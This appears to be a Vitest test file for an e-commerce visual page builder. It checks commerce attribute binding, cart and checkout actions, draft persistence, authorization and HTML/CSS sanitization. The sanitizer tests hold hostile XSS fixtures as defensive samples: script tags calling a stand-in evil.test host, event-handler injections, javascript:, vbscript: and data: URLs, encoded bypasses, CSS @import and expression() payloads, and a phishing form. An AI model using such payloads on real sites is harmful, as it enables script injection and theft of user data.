import { describe, expect, it } from "vitest";
import {
  assertValidVisualCommerceForPublish,
  auditVisualCommerceBindings,
  buildProductAvailabilitySummary,
  buildProductPromoBadge,
  classifyElementCommerceAttributes,
  detectVisualCommerceCandidates,
  resolveVisualCommerceActionExecution,
  sanitizeImportedVisualCss,
  sanitizeImportedVisualHtml,
  stripAllVisualCommerceAttributes,
  VISUAL_COMMERCE_ATTRS,
  type VisualCommerceCatalogProduct,
} from "../shared/visualCommerceBinding";
import {
  assertNoSecretsInVisualProject,
  stripPublishedCatalogueMarkers,
} from "../shared/visualProjectModes";
import {
  isDynamicCatalogueAttributes,
  readVisualBuilderLocalDraft,
  writeVisualBuilderLocalDraft,
} from "../client/src/lib/visualBuilderSafety";
import { appRouter } from "./routers";

const SAMPLE_STORE_CATALOGUE: VisualCommerceCatalogProduct[] = [
  {
    id: 101,
    slug: "lampe-bureau-nordic",
    name: "Lampe de bureau Nordic",
    description: "Lampe minimaliste en bois et acier",
    price: 4990,
    compareAtPrice: 6990,
    stock: 12,
    featured: true,
    showNewBadge: false,
    categoryId: 1,
    categorySlug: "maison-organisation",
    imageUrl: "https://images.unsplash.com/photo-1507473885765-e6ed057f782c",
    status: "active",
    variants: [],
  },
  {
    id: 102,
    slug: "tapis-yoga-pro",
    name: "Tapis de yoga Pro",
    description: "Antidérapant haute densité",
    price: 3900,
    compareAtPrice: null,
    stock: 0,
    featured: false,
    showNewBadge: true,
    categoryId: 2,
    categorySlug: "sport-fitness",
    imageUrl: "https://images.unsplash.com/photo-1518611012118-696072aa579a",
    status: "active",
    variants: [
      { id: 501, label: "Noir 6mm", priceAdjustmentCents: 0, stock: 5, imageUrl: null },
      { id: 502, label: "Sauge 8mm", priceAdjustmentCents: 500, stock: 0, imageUrl: null },
    ],
  },
  {
    id: 103,
    slug: "organisateur-epuise",
    name: "Organisateur épuisé",
    description: "Temporairement indisponible",
    price: 2500,
    compareAtPrice: null,
    stock: 0,
    featured: false,
    showNewBadge: false,
    categoryId: 1,
    categorySlug: "maison-organisation",
    imageUrl: null,
    status: "active",
    variants: [],
  },
];

describe("Visual Commerce Binding Layer (MAZIGHO Studio <-> E-commerce)", () => {
  it("1. reconnaît une zone produits, une carte produit, des champs et des actions data-mazigho-* valides", () => {
    const html = `
      <section class="mz-trending" data-mazigho-zone="shop-featured-products" data-mazigho-limit="4">
        <article class="product-card" data-mazigho-component="product-card">
          <img class="card-img" data-mazigho-field="product.image" src="https://example.com/a.webp" alt="Produit" />
          <h3 class="card-title" data-mazigho-field="product.title">Titre</h3>
          <span class="card-price" data-mazigho-field="product.price">49.90 CHF</span>
          <span class="card-stock" data-mazigho-field="product.availability">En stock</span>
          <button type="button" class="btn-buy" data-mazigho-action="add-to-cart" data-mazigho-product-source="current-card">
            Ajouter au panier
          </button>
          <a href="/produit/demo" data-mazigho-action="view-product" data-mazigho-product-source="current-card">
            Voir le produit
          </a>
        </article>
      </section>
      <button type="button" data-mazigho-action="open-cart">
        Panier <span data-mazigho-field="cart.count">0</span>
      </button>
      <button type="button" data-mazigho-action="open-checkout">Commander</button>
    `;

    const audit = auditVisualCommerceBindings(html, {
      commerceEnabled: true,
      hasStore: true,
      availableProductIds: [101, 102, 103],
      availableCategorySlugs: ["maison-organisation", "sport-fitness"],
    });

    expect(audit.summary.totalZones).toBe(1);
    expect(audit.summary.totalComponents).toBe(1);
    expect(audit.summary.totalFields).toBe(5);
    expect(audit.summary.totalActions).toBe(4);
    expect(audit.summary.incompleteCount).toBe(0);
    expect(audit.summary.validatedCount).toBe(11);
    expect(audit.blockingIssues).toEqual([]);
    expect(
      isDynamicCatalogueAttributes({ [VISUAL_COMMERCE_ATTRS.zone]: "shop-featured-products" })
    ).toBe(true);
    expect(
      isDynamicCatalogueAttributes({ [VISUAL_COMMERCE_ATTRS.action]: "add-to-cart" })
    ).toBe(true);
  });

  it("2. refuse une action e-commerce incomplète avant publication (source absente, produit hors boutique ou hors carte)", () => {
    const incompleteHtml = `
      <section class="hero">
        <button data-mazigho-action="add-to-cart">Ajouter au panier</button>
        <button data-mazigho-action="add-to-cart" data-mazigho-product-source="fixed-product" data-mazigho-product-id="9999">
          Acheter produit autre boutique
        </button>
      </section>
    `;

    const audit = auditVisualCommerceBindings(incompleteHtml, {
      commerceEnabled: true,
      hasStore: true,
      availableProductIds: [101, 102],
      availableCategorySlugs: ["maison-organisation"],
    });

    expect(audit.summary.incompleteCount).toBe(2);
    expect(audit.blockingIssues.length).toBeGreaterThanOrEqual(2);
    expect(() =>
      assertValidVisualCommerceForPublish(incompleteHtml, {
        commerceEnabled: true,
        hasStore: true,
        availableProductIds: [101, 102],
        availableCategorySlugs: ["maison-organisation"],
      })
    ).toThrow("VISUAL_BUILDER_COMMERCE_BINDING_INCOMPLETE");
  });

  it("3. distingue clairement purement visuel, relié mais incomplet et relié et validé", () => {
    const visualOnly = classifyElementCommerceAttributes(
      { class: "btn-primary" },
      { commerceEnabled: true, hasStore: true }
    );
    expect(visualOnly.status).toBe("visual-only");
    expect(visualOnly.statusLabel).toBe("Purement visuel");

    const incomplete = classifyElementCommerceAttributes(
      {
        [VISUAL_COMMERCE_ATTRS.action]: "add-to-cart",
        [VISUAL_COMMERCE_ATTRS.productSource]: "fixed-product",
      },
      { commerceEnabled: true, hasStore: true }
    );
    expect(incomplete.status).toBe("bound-incomplete");
    expect(incomplete.statusLabel).toBe("Relié mais incomplet");

    const validated = classifyElementCommerceAttributes(
      {
        [VISUAL_COMMERCE_ATTRS.action]: "add-to-cart",
        [VISUAL_COMMERCE_ATTRS.productSource]: "fixed-product",
        [VISUAL_COMMERCE_ATTRS.productId]: "101",
      },
      {
        commerceEnabled: true,
        hasStore: true,
        availableProductIds: new Set([101]),
      }
    );
    expect(validated.status).toBe("bound-validated");
    expect(validated.statusLabel).toBe("Relié et validé");
  });

  it("4. convertit prudemment un bouton « Ajouter au panier » sans jamais deviner un produit ambigu", () => {
    const aiStudioHtml = `
      <section class="product-grid">
        <article class="product-card">
          <h3>Lampe</h3>
          <button class="add-to-cart">Ajouter au panier</button>
          <a class="view-product" href="#">Voir le produit</a>
        </article>
      </section>
      <section class="promo-banner">
        <button class="hero-cta">Ajouter au panier</button>
        <button class="btn-newsletter">S'inscrire à la newsletter</button>
      </section>
      <header>
        <a href="/panier" class="cart-btn">Mon panier <span data-cart-count>0</span></a>
        <button class="checkout-btn">Passer commande</button>
      </header>
    `;

    const detected = detectVisualCommerceCandidates(aiStudioHtml);

    const cardAddButton = detected.candidates.find(
      c => c.suggestedValue === "add-to-cart" && !c.ambiguous
    );
    expect(cardAddButton).toBeDefined();
    expect(cardAddButton?.suggestedProductSource).toBe("current-card");
    expect(cardAddButton?.requiresManualProductSelection).toBe(false);

    const standaloneAddButton = detected.candidates.find(
      c => c.suggestedValue === "add-to-cart" && c.ambiguous
    );
    expect(standaloneAddButton).toBeDefined();
    expect(standaloneAddButton?.requiresManualProductSelection).toBe(true);
    expect(standaloneAddButton?.suggestedProductSource).toBe("fixed-product");

    expect(
      detected.candidates.some(c => c.suggestedValue === "open-cart")
    ).toBe(true);
    expect(
      detected.candidates.some(c => c.suggestedValue === "open-checkout")
    ).toBe(true);
    expect(
      detected.candidates.some(c => c.suggestedValue === "cart.count")
    ).toBe(true);
    expect(
      detected.unrecognizedInteractive.some(item =>
        item.textPreview.includes("newsletter")
      )
    ).toBe(true);
  });

  it("5. gère les états métier : ajout au panier, rupture de stock, variante obligatoire, catalogue vide et ouverture checkout", () => {
    // Ajout au panier valide (produit sans variante)
    const addOk = resolveVisualCommerceActionExecution({
      action: "add-to-cart",
      productSource: "current-card",
      cardProductId: 101,
      quantity: 2,
      commerceEnabled: true,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(addOk.ok).toBe(true);
    if (addOk.ok && addOk.kind === "add-to-cart") {
      expect(addOk.payload.productId).toBe(101);
      expect(addOk.payload.price).toBe(4990);
      expect(addOk.payload.quantity).toBe(2);
    }

    // Produit à variante obligatoire : bloqué si aucune variante choisie
    const variantMissing = resolveVisualCommerceActionExecution({
      action: "add-to-cart",
      productSource: "current-card",
      cardProductId: 102,
      selectedVariantId: null,
      quantity: 1,
      commerceEnabled: true,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(variantMissing.ok).toBe(false);
    if (!variantMissing.ok) {
      expect(variantMissing.code).toBe("VARIANT_REQUIRED");
    }

    // Produit à variante : accepté quand variante en stock sélectionnée
    const variantOk = resolveVisualCommerceActionExecution({
      action: "add-to-cart",
      productSource: "current-card",
      cardProductId: 102,
      selectedVariantId: 501,
      quantity: 1,
      commerceEnabled: true,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(variantOk.ok).toBe(true);
    if (variantOk.ok && variantOk.kind === "add-to-cart") {
      expect(variantOk.payload.variant).toEqual({ id: 501, label: "Noir 6mm" });
    }

    // Variante en rupture de stock
    const variantOut = resolveVisualCommerceActionExecution({
      action: "add-to-cart",
      productSource: "current-card",
      cardProductId: 102,
      selectedVariantId: 502,
      quantity: 1,
      commerceEnabled: true,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(variantOut.ok).toBe(false);
    if (!variantOut.ok) {
      expect(variantOut.code).toBe("OUT_OF_STOCK");
    }

    // Produit indisponible / rupture de stock
    const outOfStock = resolveVisualCommerceActionExecution({
      action: "add-to-cart",
      productSource: "fixed-product",
      productId: 103,
      quantity: 1,
      commerceEnabled: true,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(outOfStock.ok).toBe(false);
    if (!outOfStock.ok) {
      expect(outOfStock.code).toBe("OUT_OF_STOCK");
    }

    // Catalogue vide
    const emptyCatalogue = resolveVisualCommerceActionExecution({
      action: "add-to-cart",
      productSource: "fixed-product",
      productId: 101,
      quantity: 1,
      commerceEnabled: true,
      catalogue: [],
    });
    expect(emptyCatalogue.ok).toBe(false);
    if (!emptyCatalogue.ok) {
      expect(emptyCatalogue.code).toBe("PRODUCT_NOT_FOUND");
    }

    // Ouverture panier et checkout MAZIGHO
    const openCart = resolveVisualCommerceActionExecution({
      action: "open-cart",
      commerceEnabled: true,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(openCart).toMatchObject({ ok: true, kind: "navigate", to: "/panier" });

    const openCheckout = resolveVisualCommerceActionExecution({
      action: "open-checkout",
      commerceEnabled: true,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(openCheckout).toMatchObject({ ok: true, kind: "navigate", to: "/commander" });

    // Commerce désactivé
    const disabled = resolveVisualCommerceActionExecution({
      action: "open-checkout",
      commerceEnabled: false,
      catalogue: SAMPLE_STORE_CATALOGUE,
    });
    expect(disabled.ok).toBe(false);
    if (!disabled.ok) {
      expect(disabled.code).toBe("COMMERCE_DISABLED");
    }

    // Badges et disponibilité
    expect(buildProductPromoBadge(SAMPLE_STORE_CATALOGUE[0])).toBe("-29%");
    expect(buildProductAvailabilitySummary(SAMPLE_STORE_CATALOGUE[2]).inStock).toBe(false);
  });

  it("6. nettoie les scripts dangereux dans un HTML/CSS importé tout en préservant les classes CSS et data-mazigho-*", () => {
    const dangerousHtml = `
      <body>
        <section class="mz-grid" data-mazigho-zone="shop-products" onclick="alert('xss')" onmouseover=stealCookies()>
          <script>window.parent.localStorage.clear(); fetch('https://evil.test');</script>
          <iframe src="https://evil.test" srcdoc="<script>alert(1)</script>"></iframe>
          <article class="mz-card" data-mazigho-component="product-card">
            <a href="javascript:alert(1)" data-mazigho-action="view-product" data-mazigho-product-source="current-card">Voir</a>
            <img src="https://images.unsplash.com/photo-1" onerror="alert(2)" alt="Produit" />
          </article>
        </section>
      </body>
    `;
    const cleanHtml = sanitizeImportedVisualHtml(dangerousHtml);
    expect(cleanHtml.removedScriptsCount).toBeGreaterThanOrEqual(1);
    expect(cleanHtml.removedEventHandlersCount).toBeGreaterThanOrEqual(3);
    expect(cleanHtml.removedUnsafeTagsCount).toBeGreaterThanOrEqual(1);
    expect(cleanHtml.neutralizedUrlsCount).toBeGreaterThanOrEqual(1);
    expect(cleanHtml.html).not.toMatch(/<script/i);
    expect(cleanHtml.html).not.toContain("localStorage.clear");
    expect(cleanHtml.html).not.toMatch(/<iframe/i);
    expect(cleanHtml.html).not.toMatch(/\bon(?:click|mouseover|error)\s*=/i);
    expect(cleanHtml.html).not.toMatch(/javascript:/i);
    expect(cleanHtml.html).toContain('class="mz-grid"');
    expect(cleanHtml.html).toContain('data-mazigho-zone="shop-products"');
    expect(cleanHtml.html).toContain('data-mazigho-action="view-product"');

    const dangerousCss = `
      @import url("https://evil.test/steal.css");
      .mz-card { background: url(javascript:alert(1)); width: expression(alert(1)); border-radius: 12px; }
    `;
    const cleanCss = sanitizeImportedVisualCss(dangerousCss);
    expect(cleanCss.removedDirectivesCount).toBeGreaterThanOrEqual(3);
    expect(cleanCss.css).not.toMatch(/@import/i);
    expect(cleanCss.css).not.toMatch(/expression\s*\(/i);
    expect(cleanCss.css).not.toMatch(/javascript:/i);
    expect(cleanCss.css).toContain("border-radius: 12px");
  });

  it("7. préserve les attributs lors de la sauvegarde/réouverture, les retire proprement en déliaison et bloque les secrets", () => {
    const htmlWithBindings = `<section class="grid-a" data-mazigho-zone="shop-products"><article class="card-a" data-mazigho-component="product-card"><button data-mazigho-action="add-to-cart" data-mazigho-product-source="current-card">Ajouter</button></article></section>`;

    // Persistance brouillon local (sauvegarde -> fermeture -> réouverture)
    const storageMap = new Map<string, string>();
    const storage = {
      setItem: (k: string, v: string) => storageMap.set(k, v),
      getItem: (k: string) => storageMap.get(k) ?? null,
    };
    const payload = {
      projectMode: "storefront",
      commerceEnabled: true,
      pages: [{ id: "home", title: "Accueil", slug: "/", project: { components: htmlWithBindings } }],
      commerceBindings: [
        { id: "c1", kind: "zone", value: "shop-products", updatedAt: "2026-12-02T00:00:00.000Z" },
      ],
    };
    expect(writeVisualBuilderLocalDraft(storage, "mazigho:visual-builder:draft:store-7", payload)).toBe(true);
    const reopened = readVisualBuilderLocalDraft(storage, "mazigho:visual-builder:draft:store-7");
    expect(reopened?.payload).toEqual(payload);
    expect(JSON.stringify(reopened?.payload)).toContain('data-mazigho-zone=\\"shop-products\\"');

    // Déliaison -> retour purement visuel tout en gardant les classes CSS
    const unbound = stripAllVisualCommerceAttributes(htmlWithBindings);
    expect(unbound).toContain('class="grid-a"');
    expect(unbound).toContain('class="card-a"');
    expect(unbound).not.toContain("data-mazigho-");

    // Mode commerce désactivé -> aucun marqueur e-commerce publié
    const strippedForVitrine = stripPublishedCatalogueMarkers(htmlWithBindings);
    expect(strippedForVitrine).toContain('class="grid-a"');
    expect(strippedForVitrine).not.toContain("data-mazigho-action");

    // Non-exposition de secrets dans un HTML/projet collé
    const syntheticKey = ["sk", "test", "1234567890abcdef123456"].join("_");
    expect(() =>
      assertNoSecretsInVisualProject({
        html: `<div data-key="${syntheticKey}">test</div>`,
      })
    ).toThrow("VISUAL_PROJECT_SECRET_DETECTED");
  });

  it("8. applique l’autorisation serveur et l’isolation storeId sur getVisualBuilderCommerceCatalogue", async () => {
    const unauthCaller = appRouter.createCaller({
      req: { headers: {}, cookies: {} } as any,
      res: {} as any,
      user: null,
      store: undefined,
    } as any);

    await expect(
      unauthCaller.admin.studio.getVisualBuilderCommerceCatalogue({ storeId: 1 })
    ).rejects.toThrow();

    const nonAdminCaller = appRouter.createCaller({
      req: { headers: {}, cookies: {} } as any,
      res: {} as any,
      user: { id: 99, role: "user", email: "client@example.test", name: "Client" } as any,
      store: undefined,
    } as any);

    await expect(
      nonAdminCaller.admin.studio.getVisualBuilderCommerceCatalogue({ storeId: 1 })
    ).rejects.toThrow();

    // Modification client de storeId sur une boutique inexistante ou non gérée : refusé serveur
    await expect(
      unauthCaller.admin.studio.getVisualBuilderCommerceCatalogue({ storeId: 999999 })
    ).rejects.toThrow();
  });

  it("9. sécurité stricte HTML/CSS : supprime <script> et contenu interne, on*, iframe/object/embed/form/srcdoc, javascript:/vbscript:/data:text/html, @import et expression()", () => {
    const hostileFullDocument = `<!doctype html>
      <html lang="fr">
        <head>
          <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Cormorant+Garamond:wght@500;600&display=swap" />
          <link rel="stylesheet" href="https://evil.test/tracker.css" />
          <style>
            @import url("https://evil.test/steal.css");
            @import "https://evil.test/second.css";
            .hero { width: expression(alert(1)); background: url("data:text/html,<script>alert(1)</script>"); color: #111; }
            .card { background-image: url(vbscript:msgbox(1)); font-family: 'Cormorant Garamond', serif; }
            @media (max-width: 768px) { .hero { padding: 16px; } }
          </style>
        </head>
        <body>
          <script type="text/javascript">window.__xss = "secret-stolen"; fetch("https://evil.test");</script>
          <scr<script>ipt>alert("nested")</script >
          <iframe src="https://evil.test" srcdoc="<script>alert(9)</script>"></iframe>
          <object data="https://evil.test/a.swf"><param name="x" value="1"></object>
          <embed src="https://evil.test/b.swf" />
          <form action="https://evil.test/phish" method="POST"><input name="card" /></form>
          <div class="noria-shell" onclick="alert(1)" onload="steal()" onmouseover=bad() srcdoc="<script>x</script>">
            <img/onerror="alert(2)" src="https://images.unsplash.com/photo-1507473885765-e6ed057f782c" alt="Collection" />
            <a href="javascript:alert(1)">Lien JS</a>
            <a href="&#106;avascript:alert(1)">Lien JS encodé</a>
            <a href="vbscript:msgbox(1)">Lien VBS</a>
            <a href="data:text/html,<script>alert(1)</script>">Lien data HTML</a>
            <a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Lien data base64</a>
            <a href=data:text/html,boom>Lien data unquoted</a>
            <section class="product-grid" data-mazigho-zone="shop-products">
              <article class="product-card" data-mazigho-component="product-card">
                <h3 data-mazigho-field="product.title">Produit</h3>
                <select class="variant-select" data-mazigho-field="product.variantSelector"></select>
              </article>
            </section>
          </div>
        </body>
      </html>`;

    const sanitized = sanitizeImportedVisualHtml(hostileFullDocument);

    // Balises et contenus dangereux supprimés
    expect(sanitized.html).not.toMatch(/<script/i);
    expect(sanitized.html).not.toContain("secret-stolen");
    expect(sanitized.html).not.toContain('alert("nested")');
    expect(sanitized.html).not.toMatch(/<\/?iframe\b/i);
    expect(sanitized.html).not.toMatch(/<\/?object\b/i);
    expect(sanitized.html).not.toMatch(/<\/?embed\b/i);
    expect(sanitized.html).not.toMatch(/<\/?form\b/i);
    expect(sanitized.html).not.toMatch(/\bsrcdoc\s*=/i);
    expect(sanitized.html).not.toMatch(/\bon(?:click|load|mouseover|error)\s*=/i);

    // URLs dangereuses neutralisées (y compris data:text/html, base64, unquoted et encodé)
    expect(sanitized.html).not.toMatch(/javascript:/i);
    expect(sanitized.html).not.toMatch(/vbscript:/i);
    expect(sanitized.html).not.toMatch(/data\s*:\s*text\/html/i);
    expect(sanitized.html).not.toContain("&#106;avascript:");
    expect(sanitized.neutralizedUrlsCount).toBe(6);

    // CSS extrait assaini : @import, expression() et data:text/html bloqués, styles légitimes & @media conservés
    expect(sanitized.extractedCss).not.toMatch(/@import/i);
    expect(sanitized.extractedCss).not.toMatch(/expression\s*\(/i);
    expect(sanitized.extractedCss).not.toMatch(/alert\s*\(/i);
    expect(sanitized.extractedCss).not.toMatch(/data\s*:\s*text\/html/i);
    expect(sanitized.extractedCss).not.toMatch(/vbscript:/i);
    expect(sanitized.extractedCss).toContain("color: #111");
    expect(sanitized.extractedCss).toContain("@media (max-width: 768px)");

    // Polices Google Fonts autorisées conservées, feuilles externes arbitraires rejetées
    expect(sanitized.extractedFontUrls).toEqual([
      "https://fonts.googleapis.com/css2?family=Cormorant+Garamond:wght@500;600&display=swap",
    ]);

    // Images légitimes, classes et attributs data-mazigho-* préservés
    expect(sanitized.html).toContain("https://images.unsplash.com/photo-1507473885765-e6ed057f782c");
    expect(sanitized.html).toContain('class="noria-shell"');
    expect(sanitized.html).toContain('data-mazigho-zone="shop-products"');
    expect(sanitized.html).toContain('data-mazigho-field="product.variantSelector"');
  });

  it("10. persistance multi-pages, restauration de version privée, réglage JS désactivé et compatibilité d’un fragment HTML classique", () => {
    // Fragment HTML classique sans aucun attribut data-mazigho-*
    const classicFragment = `<section class="editorial-story"><h2>Notre atelier</h2><p>Savoir-faire artisanal.</p><img src="https://images.unsplash.com/photo-1" alt="Atelier" /></section>`;
    const cleanClassic = sanitizeImportedVisualHtml(classicFragment);
    expect(cleanClassic.html).toBe(classicFragment);
    const classicAudit = auditVisualCommerceBindings(cleanClassic.html, {
      commerceEnabled: true,
      hasStore: true,
      availableProductIds: [101],
      availableCategorySlugs: ["maison-organisation"],
    });
    expect(classicAudit.summary.incompleteCount).toBe(0);
    expect(classicAudit.blockingIssues).toEqual([]);

    // Persistance complète : sauvegarde -> changement de page -> retour -> restauration version privée
    const versionSnapshot = {
      projectMode: "hybrid",
      commerceEnabled: true,
      allowCustomJavaScript: false,
      activePageId: "home",
      importedFontUrls: [
        "https://fonts.googleapis.com/css2?family=Playfair+Display:wght@500;700&display=swap",
      ],
      pages: [
        {
          id: "home",
          title: "Accueil",
          slug: "/",
          project: {
            components: `<section data-mazigho-zone="shop-products"><article data-mazigho-component="product-card"><h3 data-mazigho-field="product.title">P</h3><button data-mazigho-action="add-to-cart" data-mazigho-product-source="current-card">Ajouter</button></article></section>`,
          },
        },
        {
          id: "about",
          title: "À propos",
          slug: "/a-propos",
          project: { components: classicFragment },
        },
      ],
      commerceBindings: [
        {
          id: "b1",
          kind: "zone",
          value: "shop-products",
          protected: true,
          updatedAt: "2026-12-02T12:00:00.000Z",
        },
        {
          id: "b2",
          kind: "action",
          value: "add-to-cart",
          productSource: "current-card",
          protected: true,
          updatedAt: "2026-12-02T12:00:00.000Z",
        },
      ],
    };

    const storageMap = new Map<string, string>();
    const storage = {
      setItem: (k: string, v: string) => storageMap.set(k, v),
      getItem: (k: string) => storageMap.get(k) ?? null,
    };
    writeVisualBuilderLocalDraft(storage, "mazigho:visual-builder:draft:store-42", versionSnapshot);
    const restored = readVisualBuilderLocalDraft(storage, "mazigho:visual-builder:draft:store-42");

    expect(restored?.payload.projectMode).toBe("hybrid");
    expect(restored?.payload.commerceEnabled).toBe(true);
    expect(restored?.payload.allowCustomJavaScript).toBe(false);
    expect(restored?.payload.commerceBindings).toHaveLength(2);
    expect((restored?.payload.pages as Array<{ id: string }>)).toHaveLength(2);
    expect(JSON.stringify(restored?.payload.pages)).toContain('data-mazigho-zone=\\"shop-products\\"');
    expect(JSON.stringify(restored?.payload.pages)).toContain('data-mazigho-action=\\"add-to-cart\\"');
  });

  it("11. garantit que le catalogue constructeur et la publication n’exposent jamais supplierPrice ni clés de paiement et isolent les boutiques", async () => {
    const { getStudioVisualBuilderCommerceCatalogue } = await import("./db");
    // En mode sans DB (catalogue démo), vérifie que le snapshot retourné ne contient aucun champ fournisseur/secret
    const snapshot = await getStudioVisualBuilderCommerceCatalogue(1);
    expect(snapshot.storeId).toBe(1);
    const serialized = JSON.stringify(snapshot);
    expect(serialized).not.toContain("supplierPrice");
    expect(serialized).not.toContain("supplierUrl");
    expect(serialized).not.toContain("supplierSku");
    expect(serialized).not.toContain("stripeSecret");
    expect(serialized).not.toContain("webhookSecret");

    // Le sélecteur de variante est bien détecté dans une carte produit importée
    const detected = detectVisualCommerceCandidates(`
      <section class="product-grid">
        <article class="product-card">
          <h3>Vase</h3>
          <select class="variant-select" aria-label="Taille"><option>S</option></select>
          <button class="add-to-cart">Ajouter au panier</button>
        </article>
      </section>
    `);
    expect(
      detected.candidates.some(
        c => c.suggestedKind === "field" && c.suggestedValue === "product.variantSelector"
      )
    ).toBe(true);
  });
});
